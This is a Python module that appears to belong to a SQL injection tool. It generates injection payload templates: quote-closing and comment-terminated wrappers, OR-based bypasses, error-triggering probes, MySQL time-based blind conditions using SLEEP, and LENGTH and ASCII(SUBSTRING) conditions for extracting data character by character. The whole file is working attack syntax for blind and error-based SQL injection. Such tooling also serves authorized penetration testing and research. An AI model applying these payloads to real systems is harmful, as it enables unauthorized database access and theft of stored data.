"""SQL syntax for the five basic techniques. Nothing here performs I/O."""

from __future__ import annotations

import re
from typing import List, Tuple

from .models import ErrorProbe, Wrapper

# Two independent, unrelated pairs of constant conditions.
CONDITION_PAIRS: Tuple[Tuple[str, str], ...] = (("1=1", "1=2"), ("2=2", "2=3"))


def _literal_base(original: str, *, numeric_ok: bool = False) -> str:
    """Keep a harmless original value so a valid row remains selected."""
    if numeric_ok and re.fullmatch(r"-?\d{1,18}", original):
        return original
    if re.fullmatch(r"[A-Za-z0-9_.-]{1,64}", original):
        return original
    return "1"


def integer_wrappers(original: str) -> List[Wrapper]:
    # In a numeric context a harmless original numeric literal is reused;
    # an arbitrary string such as "alice" is not a valid numeric expression.
    if re.fullmatch(r"-?\d{1,18}", original):
        base = original
    else:
        base = "1"
    return [
        Wrapper(
            name="integer_and",
            kind="integer",
            label="整数条件 AND",
            sql="{base} AND ({expr})",
            base=base,
        ),
        Wrapper(
            name="integer_or",
            kind="integer",
            label="整数条件 OR",
            sql="{base} OR ({expr}) OR 1=0",
            base="0",
        ),
    ]


def string_wrappers(original: str) -> List[Wrapper]:
    base = _literal_base(original)
    fallback_base = "sqli_helper_no_match_0"
    return [
        Wrapper(
            name="single_pair",
            kind="single",
            label="单引号闭合（成对引号）",
            sql="{base}' AND ({expr}) AND '1'='1",
            base=base,
        ),
        Wrapper(
            name="double_pair",
            kind="double",
            label="双引号闭合（成对引号）",
            sql='{base}" AND ({expr}) AND "1"="1',
            base=base,
        ),
        Wrapper(
            name="single_comment",
            kind="single",
            label="单引号闭合（行注释收尾）",
            sql="{base}' AND ({expr}) -- ",
            base=base,
        ),
        Wrapper(
            name="double_comment",
            kind="double",
            label="双引号闭合（行注释收尾）",
            sql='{base}" AND ({expr}) -- ',
            base=base,
        ),
        Wrapper(
            name="single_or",
            kind="single",
            label="单引号闭合（OR 方式）",
            sql="{base}' OR ({expr}) OR '0'='1",
            base=fallback_base,
        ),
        Wrapper(
            name="double_or",
            kind="double",
            label="双引号闭合（OR 方式）",
            sql='{base}" OR ({expr}) OR "0"="1',
            base=fallback_base,
        ),
    ]


def page_wrappers(original: str, *, requested_kind: str) -> List[Wrapper]:
    integer = integer_wrappers(original)
    strings = string_wrappers(original)
    if requested_kind == "integer":
        return integer
    if requested_kind == "string":
        return strings
    # Boolean and auto searches try numeric first, then quote contexts.
    return integer + strings


def time_wrappers(original: str) -> List[Wrapper]:
    """Only single-evaluation AND contexts; OR could evaluate SLEEP per row."""
    allowed = {"integer_and", "single_pair", "double_pair", "single_comment", "double_comment"}
    return [w for w in page_wrappers(original, requested_kind="all") if w.name in allowed]


def error_probes(original: str) -> List[ErrorProbe]:
    base = _literal_base(original, numeric_ok=True)
    if len(base) > 32:
        base = "1"
    return [
        ErrorProbe("quote_single", "单引号截断", base + "'"),
        ErrorProbe("quote_double", "双引号截断", base + '"'),
        ErrorProbe("tail_and", "残缺的 AND", base + " AND"),
        ErrorProbe("quoted_tail_and", "引号后的残缺 AND", base + "' AND"),
    ]


def mysql_if(condition: str, sleep_seconds: float) -> str:
    """MySQL/MariaDB boolean-to-time conversion; only for single-row AND contexts."""
    seconds = format(float(sleep_seconds), "g")
    return "IF((%s),SLEEP(%s),0)" % (condition, seconds)


def length_condition(expression: str, bound: int) -> str:
    return "LENGTH((%s)) > %d" % (expression, bound)


def length_equals_condition(expression: str, length: int) -> str:
    return "LENGTH((%s)) = %d" % (expression, length)


def length_valid_condition(expression: str) -> str:
    return "LENGTH((%s)) >= 0" % expression


def is_null_condition(expression: str) -> str:
    return "((%s)) IS NULL" % expression


def ascii_condition(expression: str, position: int, bound: int) -> str:
    return "ASCII(SUBSTRING((%s),%d,1)) > %d" % (expression, position, bound)


def ascii_equals_condition(expression: str, position: int, code: int) -> str:
    return "ASCII(SUBSTRING((%s),%d,1)) = %d" % (expression, position, code)
